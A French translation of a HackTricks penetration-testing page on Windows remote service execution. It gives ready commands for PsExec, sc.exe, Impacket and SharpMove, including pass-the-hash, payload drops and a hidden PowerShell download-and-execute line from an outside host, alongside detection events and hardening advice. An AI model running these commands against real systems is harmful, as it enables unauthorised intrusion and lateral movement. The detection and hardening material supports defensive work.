# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Exécution de services à distance (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Comment fonctionnent-ils ?

Ces techniques détournent à distance le Gestionnaire de contrôle des services Windows (SCM) via SMB/RPC pour exécuter des commandes sur un hôte cible. Le protocole distant du Gestionnaire de contrôle des services (SCMR) est l’interface basée sur RPC permettant de configurer et de contrôler les services Windows sur un ordinateur distant. Avec des autorisations suffisantes, un opérateur peut créer ou reconfigurer un service dont le chemin du binaire contient une commande, puis démarrer ce service pour l’exécuter à distance.<sup>[[5]](#references)</sup> Le déroulement habituel est le suivant :

1. S’authentifier auprès de la cible via SMB/RPC (TCP/445) ; accéder au partage ADMIN$ lorsque la variante choisie doit y déposer un fichier ou y récupérer une sortie.
2. Copier un exécutable ou spécifier une ligne de commande LOLBAS que le service exécutera.
3. Créer un service à distance via le SCM (MS-SCMR sur \PIPE\svcctl) en lui associant cette commande ou ce binaire.
4. Démarrer le service pour exécuter la charge utile et, éventuellement, capturer stdin/stdout via un canal nommé.
5. Arrêter le service et effectuer le nettoyage (supprimer le service et tous les binaires déposés).

Requirements/prereqs:
- Être administrateur local sur la cible (SeCreateServicePrivilege) ou disposer explicitement des droits de création de services sur la cible.
- SMB (445) accessible et gestion des services à distance autorisée par le pare-feu de l’hôte ; ADMIN$ doit être disponible pour les variantes qui l’utilisent afin d’y déposer un fichier ou d’y récupérer une sortie.
- Restrictions UAC à distance : avec des comptes locaux, le filtrage des jetons peut bloquer les droits d’administration sur le réseau, sauf si le compte Administrateur intégré est utilisé ou si LocalAccountTokenFilterPolicy=1.
- Kerberos ou NTLM : l’utilisation d’un nom d’hôte/FQDN active Kerberos ; une connexion par adresse IP bascule souvent vers NTLM (et peut être bloquée dans les environnements renforcés).

Si aucun compte de service n’est spécifié, `CreateService` utilise `LocalSystem`, qui dispose de privilèges locaux étendus. Cela explique l’impact important d’une exécution SCM réussie. Elle ne désactive pas intrinsèquement l’UAC ni Microsoft Defender : l’appelant doit toujours disposer de droits SCM à distance, et les outils de contrôle des terminaux peuvent inspecter ou bloquer le service ou la charge utile.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>ScExec/WinExec manuel via sc.exe

Voici une méthode minimale de création de service. L’image du service peut être un EXE déposé ou un outil LOLBAS comme cmd.exe ou powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Attendez-vous à une erreur de délai d’attente au démarrage d’un EXE qui n’est pas un service ; l’exécution a tout de même lieu.
- Pour rester plus discret du point de vue OPSEC, privilégiez les commandes sans fichier (cmd /c, powershell -enc) ou supprimez les artefacts déposés.

Retrouvez des étapes plus détaillées dans : https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Outils et exemples

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe de Sysinternals

- Outil d’administration classique qui utilise SMB pour déposer PSEXESVC.exe dans ADMIN$, installer un service temporaire (nom par défaut PSEXESVC) et relayer les E/S via des canaux nommés.
- Exemples d’utilisation :<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Vous pouvez le lancer directement depuis Sysinternals Live via WebDAV :

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Génère des événements d’installation/désinstallation de service (le nom du service est souvent PSEXESVC, sauf si -r est utilisé) et crée C:\Windows\PSEXESVC.exe pendant l’exécution.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (similaire à PsExec)

- Utilise un service intégré de type RemCom. Dépose un binaire de service temporaire (souvent avec un nom aléatoire) via ADMIN$, crée un service (par défaut, souvent RemComSvc) et relaie les E/S via un canal nommé.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Sur Kali, les exemples Impacket peuvent se trouver dans `/usr/share/doc/python3-impacket/examples/`. Si aucun mot de passe n’est fourni, l’outil en demande un. L’option `-k` d’Impacket demande une authentification Kerberos plutôt que NTLM, généralement en utilisant le cache d’identifiants actuel ou les identifiants fournis.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefacts
- Fichier EXE temporaire dans C:\Windows\ (8 caractères aléatoires). Le nom du service est RemComSvc par défaut, sauf remplacement.

### Impacket smbexec.py (SMBExec)

- Crée un service temporaire qui lance cmd.exe et utilise un canal nommé pour les E/S. Évite généralement de déposer une charge utile EXE complète ; l’exécution des commandes est semi-interactive.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral et SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implémente plusieurs méthodes de déplacement latéral, notamment l’exécution via un service.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) prend en charge l’exécution distante authentifiée via SCM et plusieurs autres mécanismes Windows, notamment la modification/création de services.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Vous pouvez également utiliser CrackMapExec pour exécuter des commandes via différents mécanismes (psexec/smbexec/wmiexec) :

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec avec SharpMove

L’action SCM crée un service nommé `WindowsDebug` et le fait pointer vers une charge utile déjà présente sur l’hôte distant.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, détection et artefacts

Artefacts typiques sur l’hôte/le réseau lors de l’utilisation de techniques similaires à PsExec :
- Événements de sécurité 4624 (type d’ouverture de session 3) et 4672 (privilèges spéciaux) sur la cible pour le compte administrateur utilisé.
- Événements de sécurité 5140/5145 File Share et File Share Detailed indiquant l’accès à ADMIN$ ainsi que la création/l’écriture de fichiers binaires de service (p. ex. PSEXESVC.exe ou un fichier .exe de 8 caractères aléatoires).
- **Système** 7045 du Service Control Manager signalant l’installation d’un service sur la cible : noms tels que PSEXESVC, RemComSvc ou un nom personnalisé (`-r` / `-service-name`). Cela prouve qu’un service a été installé, pas que son image a été exécutée. Faites correspondre son horodatage et son chemin d’image aux événements de processus ou à une entrée de préchargement d’image de service correspondante, si disponible.<sup>[[4]](#references)</sup>
- Sysmon 1 (création de processus) pour services.exe ou l’image du service, 3 (connexion réseau), 11 (création de fichier) dans C:\Windows\, 17/18 (création/connexion de canal) pour des canaux tels que \\.\pipe\psexesvc, \\.\pipe\remcom_*, ou des variantes aléatoires.
- Artefact de registre pour le CLUF de Sysinternals : HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 sur l’hôte de l’opérateur (sauf suppression).

Pistes de recherche
- Déclenchez une alerte lors de l’installation de services dont ImagePath contient cmd.exe /c, powershell.exe ou des emplacements TEMP.
- Recherchez les créations de processus dont ParentImage est C:\Windows\PSEXESVC.exe ou les processus enfants de services.exe exécutés en tant que LOCAL SYSTEM et lançant des interpréteurs de commandes.
- Signalez les canaux nommés se terminant par -stdin/-stdout/-stderr ou contenant des noms de canaux connus de clones de PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Résolution des problèmes courants
- Accès refusé (5) lors de la création de services : l’utilisateur n’est pas réellement administrateur local, les restrictions UAC à distance s’appliquent aux comptes locaux, ou la protection anti-altération de l’EDR bloque le chemin du binaire du service.
- `The network path was not found (53)` ou connexion impossible à ADMIN$ : le pare-feu bloque SMB/RPC ou les partages administratifs sont désactivés.
- Kerberos échoue, mais NTLM est bloqué : connectez-vous à l’aide du nom d’hôte/FQDN (et non de l’adresse IP), vérifiez les SPN ou fournissez -k/-no-pass avec des tickets lorsque vous utilisez Impacket.
- Le démarrage du service expire, mais la charge utile s’est exécutée : c’est attendu si le binaire n’est pas un véritable binaire de service ; capturez la sortie dans un fichier ou utilisez smbexec pour obtenir des E/S en direct.

## <span class="translation-source-anchor" id="hardening-notes"></span>Remarques sur le renforcement de la sécurité
- Windows 11 24H2 et Windows Server 2025 exigent par défaut la signature SMB pour les connexions sortantes (et entrantes sous Windows 11). Cela ne perturbe pas l’utilisation légitime de PsExec avec des identifiants valides, mais empêche les attaques par relais SMB non signé et peut affecter les appareils qui ne prennent pas en charge la signature.<sup>[[2]](#references)</sup>
- Le nouveau blocage de NTLM par le client SMB (Windows 11 24H2/Server 2025) peut empêcher le recours à NTLM lors d’une connexion par adresse IP ou à des serveurs non Kerberos. Dans les environnements renforcés, cela empêchera l’utilisation de PsExec/SMBExec avec NTLM ; utilisez Kerberos (nom d’hôte/FQDN) ou configurez des exceptions si cela est légitimement nécessaire.<sup>[[2]](#references)</sup>
- Principe du moindre privilège : limitez l’appartenance au groupe des administrateurs locaux, privilégiez l’administration juste-à-temps/juste suffisante (JIT/JEA), appliquez LAPS et surveillez les installations de services (événement 7045) en configurant des alertes.

## <span class="translation-source-anchor" id="see-also"></span>Voir aussi

- Exécution à distance basée sur WMI (souvent davantage sans fichier) :

{{#ref}}
./wmiexec.md
{{#endref}}

- Exécution à distance basée sur WinRM :

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Renforcement de la sécurité SMB dans Windows Server 2025 et Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Utiliser des identifiants pour prendre le contrôle de machines Windows - Partie 2 (PSExec et services)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Résoudre les redémarrages inattendus à l’aide des journaux d’événements système](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Spécifications ouvertes Microsoft - Présentation du protocole distant Service Control Manager](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - compte LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - fonction `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
